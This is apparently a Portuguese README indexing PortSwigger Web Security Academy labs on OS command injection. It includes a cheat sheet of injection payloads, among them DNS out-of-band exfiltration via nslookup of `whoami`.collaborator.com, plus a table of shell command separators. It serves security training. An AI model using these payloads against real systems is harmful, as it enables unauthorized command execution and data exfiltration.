# OS Command Injection

> Labs do PortSwigger Web Security Academy sobre OS Command Injection.

## Índice

| # | Arquivo | Nome do Lab | Nível |
|---|---------|-------------|-------|
| 01 | [lab-01-command-injection-simple.md](lab-01-command-injection-simple.md) | OS command injection, simple case | Apprentice |
| 02 | [lab-02-blind-time-delay.md](lab-02-blind-time-delay.md) | Blind OS command injection with time delays | Practitioner |
| 03 | [lab-03-blind-output-redirect.md](lab-03-blind-output-redirect.md) | Blind OS command injection with output redirection | Practitioner |
| 04 | [lab-04-blind-oob-dns.md](lab-04-blind-oob-dns.md) | Blind OS command injection with out-of-band interaction | Practitioner |
| 05 | [lab-05-blind-oob-exfiltracao.md](lab-05-blind-oob-exfiltracao.md) | Blind OS command injection with out-of-band data exfiltration | Practitioner |

## Referência Rápida de Payloads

| Técnica | Payload chave |
|---------|--------------|
| In-band direto | `\| whoami` |
| Blind via delay | `\|\| ping -c 10 127.0.0.1 \|\|` |
| Blind via arquivo | `\|\| whoami > /var/www/images/out.txt \|\|` |
| Blind OOB DNS | `\|\| nslookup collaborator.com \|\|` |
| Blind OOB exfiltração | `` \|\| nslookup `whoami`.collaborator.com \|\| `` |

## Separadores de Comandos Shell

| Caractere | Comportamento | Sistemas |
|-----------|--------------|---------|
| `\|` | Pipe | Unix + Windows |
| `\|\|` | OR | Unix + Windows |
| `&` | Background | Unix + Windows |
| `&&` | AND | Unix + Windows |
| `;` | Separador | Unix |
| `` `cmd` `` | Substituição inline | Unix |
| `$(cmd)` | Substituição de comando | Unix |
